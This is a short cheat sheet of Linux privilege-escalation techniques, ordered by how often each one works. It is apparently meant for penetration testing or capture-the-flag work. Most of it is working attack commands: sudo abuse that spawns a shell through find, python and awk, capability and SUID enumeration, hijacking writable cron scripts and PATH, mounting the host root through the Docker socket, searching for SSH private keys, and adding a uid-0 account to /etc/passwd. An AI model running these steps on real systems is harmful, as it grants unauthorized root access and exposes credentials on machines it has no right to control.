# Linux privesc — checks in hit-rate order

1. **sudo**: `sudo -l`. Hits: `(ALL) NOPASSWD`; wildcard paths like
   `/usr/bin/find *` (run it with your own args: `find . -exec /bin/sh \; -quit`);
   `/usr/bin/python3` (`import os; os.system('/bin/sh')`);
   `/usr/bin/awk` (`awk 'BEGIN {system("/bin/sh")}'`); vim/nano/editor.
2. **Capabilities**: `getcap -r / 2>/dev/null`. `cap_setuid+ep` on a binary →
   a setuid shim; `cap_dac_read_search+ep` → read anything.
3. **Writable cron**: `ls -la /etc/cron* /var/spool/cron` plus the scripts they
   invoke. A writable script — or a writable dir on its PATH — is root at the
   next tick.
4. **PATH hijack**: a sudo-allowed command that calls another tool by bare name;
   drop your `tool` earlier in PATH (only if that dir is writable — check the
   PATH the cron/sudo actually uses).
5. **Docker socket**: `/var/run/docker.sock` writable →
   `docker run -v /:/host alpine chroot /host whoami`.
6. **SSH keys**: `find / -name 'id_rsa*' -o -name 'authorized_keys' 2>/dev/null`
   readable → log in as that user, re-run this list as them.
7. **/etc/passwd writable** (or `useradd`/`usermod` via sudo) → append an
   account that maps to uid 0.
8. **Kernel LPE (last resort)**: `uname -r`; match against KEV/CVE for that exact
   version; only when the rest is DEAD and the box matches.
9. **SUID binaries**: `find / -perm -4000 2>/dev/null` — cross-reference GTFOBins
   for anything beyond the obvious (sudo, vim, python).
10. **Polkit/DBus, sudoers.d includes, env files**: linpeas flags these — work
    whatever it flagged that sits above the baseline in this list.
